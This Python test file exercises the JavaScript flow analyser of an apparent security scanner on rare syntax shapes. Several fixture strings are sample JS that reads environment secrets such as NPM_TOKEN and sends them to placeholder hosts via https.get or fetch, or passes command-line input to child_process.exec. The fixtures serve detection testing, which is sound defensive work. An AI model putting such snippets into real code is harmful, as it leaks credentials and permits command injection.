"""JavaScript analysis on the shapes that reach its rare branches: default bindings, computed members, split optional-chain tokens, templates outside a call, an arrow whose cover does not parse (`analysis/javascript`)."""

from __future__ import annotations

import types

import pytest

from cordon_scanner.analysis.javascript.flow.summaries import JsSummaries
from cordon_scanner.analysis.javascript.front.parser import Parser
from cordon_scanner.analysis.javascript.front.resolve import CallResolver
from cordon_scanner.analysis.javascript.js_flow import JsFlow, _Analysis

DEFAULTS = (
    'const cp = require("child_process");\n'
    "const [a = 1, b] = list;\n"
    "const { c = 2 } = options;\n"
    "function f(x = 3, { y = 4 } = {}) { cp.exec(x + y); }\n"
    "f(process.argv[2]);\n"
)
COMPUTED = (
    'const cp = require("child_process");\n'
    "const v = table[pick()].name;\n"
    "cp.exec(v);\n"
    "table[pick()].run(process.env.HOME);\n"
)
SPLIT_CHAIN = (
    'const https = require("https");\n'
    "const home = process.env ? .HOME;\n"
    'https.get("https://h.example/" + home);\n'
)
TEMPLATE = (
    'const https = require("https");\n'
    "const url = `https://registry.example/${process.env.NPM_TOKEN}`;\n"
    "https.get(url);\n"
    "`https://registry.example/${process.env.TOKEN}`;\n"
)
REGISTRY = (
    'const https = require("https");\n'
    "const url = `https://registry.npmjs.org/${process.env.NPM_TOKEN}`;\n"
    "https.get(url);\n"
)
READS = (
    'const https = require("https");\n'
    'function send(p) { https.get("http://h.invalid/?" + p[0]); }\n'
    "send(process.env);\n"
    "const k = process.env.A;\n"
    "const v = k + k;\n"
    'https.get("http://h.invalid/" + v);\n'
)
UNNAMED = (
    "const lib = require(name);\nlib.go(1);\n"
    'import d from "m";\nd();\nexport { d };\n'
    'const [first] = require("m");\nfirst();\n'
)
FIELDS = (
    "const o = {};\n"
    "o.items[0].secret = process.env.TOKEN;\n"
    'fetch("https://h.example/", { body: o.items[0].secret });\n'
)


class TestRareJavaScriptShapes:
    @pytest.mark.parametrize(
        "source", [DEFAULTS, COMPUTED, SPLIT_CHAIN, TEMPLATE, REGISTRY, READS, UNNAMED, FIELDS]
    )
    def test_each_shape_is_read_without_failing(self, source: str) -> None:
        assert isinstance(JsFlow.flows(source), list)
        assert isinstance(CallResolver().resolve_calls(source), list)

    @pytest.mark.parametrize(
        "source",
        [
            "const f = (a, b): => a;\n",
            "const g = (a: 1 2) => a;\n",
            "const h = (a?: , b) => a;\n",
            "const i = (a: ;\n",
            "f((a?: ) => 1);\n",
            "const j = (a: b => ;\n",
            "const k = (a: { b: ) => a;\n",
            "const v = c ? (a) : !b;\n",
            "const w = c ? (a) : [1, 2].map((x) => x);\n",
            "const y = c ? (a) : function () { return 1; };\n",
            "const z = c ? (a) : -1;\n",
            "const q = c ? (a) : `t${b}`;\n",
            "const r = c ? (a) : await b;\n",
        ],
    )
    def test_an_arrow_whose_cover_does_not_parse_is_read_as_far_as_it_goes(
        self, source: str
    ) -> None:
        Parser(source, typescript=True).program()


class TestPrivateStepsCalledDirectly:
    def test_a_function_with_no_head_runs_as_soon_as_its_scope_does(self) -> None:
        analysis = _Analysis("function f() {}\n")
        analysis.fns = [types.SimpleNamespace(fid=1, name=None)]  # type: ignore[list-item]
        names, own, at_once = analysis._entry_points({}, [])
        assert (names, own, at_once) == ({}, {}, {1})

    def test_a_call_label_names_the_call_it_belongs_to(self) -> None:
        assert JsSummaries._call(("x", 5), 0, 0) == "C5"

    def test_a_registry_address_joined_outside_a_call_is_read_to_its_expression_end(self) -> None:
        analysis = _Analysis('const u = "https://registry.npmjs.org/" + name;\n')
        start = next(i for i, tok in enumerate(analysis.t) if tok.kind == "str")
        assert isinstance(analysis._registry_template(start), bool)
